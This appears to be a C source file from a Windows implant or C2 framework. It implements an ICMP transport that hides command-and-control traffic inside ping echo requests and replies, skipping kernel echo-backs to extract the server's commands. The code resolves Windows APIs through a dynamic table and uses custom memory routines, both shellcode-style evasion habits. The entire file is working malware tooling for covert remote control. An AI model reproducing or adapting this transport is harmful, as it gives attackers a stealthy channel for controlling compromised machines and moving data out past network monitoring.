/*
 * ICMP transport using Windows IcmpSendEcho API.
 *
 * IcmpSendEcho sends an echo request with our C2 data and blocks
 * until the server's reply arrives. The reply payload contains
 * the server's C2 response. Clean and simple — no raw sockets.
 */

#include "icmp_transport.h"

static void sc_memcpy_t(void *dst, const void *src, size_t n)
{
    uint8_t *d = (uint8_t *)dst;
    const uint8_t *s = (const uint8_t *)src;
    while (n--) *d++ = *s++;
}

static void sc_memset_t(void *dst, int c, size_t n)
{
    uint8_t *d = (uint8_t *)dst;
    while (n--) *d++ = (uint8_t)c;
}

int icmp_transport_init(icmp_transport_t *ctx, const char *server_ip)
{
    sc_memset_t(ctx, 0, sizeof(*ctx));

    /* Initialize Winsock (needed for inet_addr) */
    uint8_t wsa_data[512];
    if (api.WSAStartup) {
        api.WSAStartup(0x0202, wsa_data);
    }

    /* Resolve server IP */
    ctx->dest_addr = api.inet_addr(server_ip);
    if (ctx->dest_addr == 0 || ctx->dest_addr == 0xFFFFFFFF)
        return -1;

    /* Open ICMP handle */
    ctx->icmp_handle = api.IcmpCreateFile();
    if (ctx->icmp_handle == INVALID_HANDLE_VALUE)
        return -1;

    return 0;
}

void icmp_transport_close(icmp_transport_t *ctx)
{
    if (ctx->icmp_handle && ctx->icmp_handle != INVALID_HANDLE_VALUE) {
        api.IcmpCloseHandle(ctx->icmp_handle);
        ctx->icmp_handle = 0;
    }
}

int icmp_transport_exchange(icmp_transport_t *ctx,
                            const uint8_t *send_data, uint16_t send_len,
                            uint8_t *reply_data, uint16_t *reply_len,
                            uint32_t timeout_ms)
{
    /*
     * IcmpSendEcho sends an echo request containing our data and blocks
     * until a reply is received. The server's ICMP listener receives our
     * echo request, processes the C2 data, and sends back an echo reply
     * containing the C2 response.
     *
     * The reply buffer must be large enough for ICMP_ECHO_REPLY + data.
     * Minimum: sizeof(ICMP_ECHO_REPLY) + 8 + send_len
     */
    DWORD reply_buf_size = sizeof(ctx->reply_buf);

    DWORD ret = api.IcmpSendEcho(
        ctx->icmp_handle,
        ctx->dest_addr,
        (LPVOID)send_data,
        send_len,
        0,                    /* IP options (none) */
        ctx->reply_buf,
        reply_buf_size,
        timeout_ms);

    if (ret == 0)
        return -1;  /* Timeout or error */

    /* Parse replies — IcmpSendEcho returns an array of ICMP_ECHO_REPLY
     * structures in the buffer.  The remote kernel echo-back contains
     * the same data we sent; the C2 listener responds with different
     * data.  Skip echo-backs and use the first genuine C2 reply. */
    ICMP_ECHO_REPLY *replies = (ICMP_ECHO_REPLY *)ctx->reply_buf;

    for (DWORD i = 0; i < ret; i++) {
        ICMP_ECHO_REPLY *r = &replies[i];

        if (r->Status != 0)  /* IP_SUCCESS = 0 */
            continue;

        if (r->DataSize == 0 || r->Data == 0)
            continue;

        /* Check for kernel echo-back: reply data matches sent data */
        if (r->DataSize == send_len && send_len > 0 && r->Data != 0) {
            const uint8_t *rd = (const uint8_t *)r->Data;
            int same = 1;
            for (uint16_t j = 0; j < send_len; j++) {
                if (rd[j] != send_data[j]) { same = 0; break; }
            }
            if (same) continue; /* Skip kernel echo-back */
        }

        /* This is a genuine C2 reply */
        uint16_t copy_len = r->DataSize;
        if (copy_len > 1400) copy_len = 1400;

        sc_memcpy_t(reply_data, r->Data, copy_len);
        *reply_len = copy_len;
        return 0;
    }

    /* All replies were echo-backs or errors — no valid C2 response */
    return -1;
}
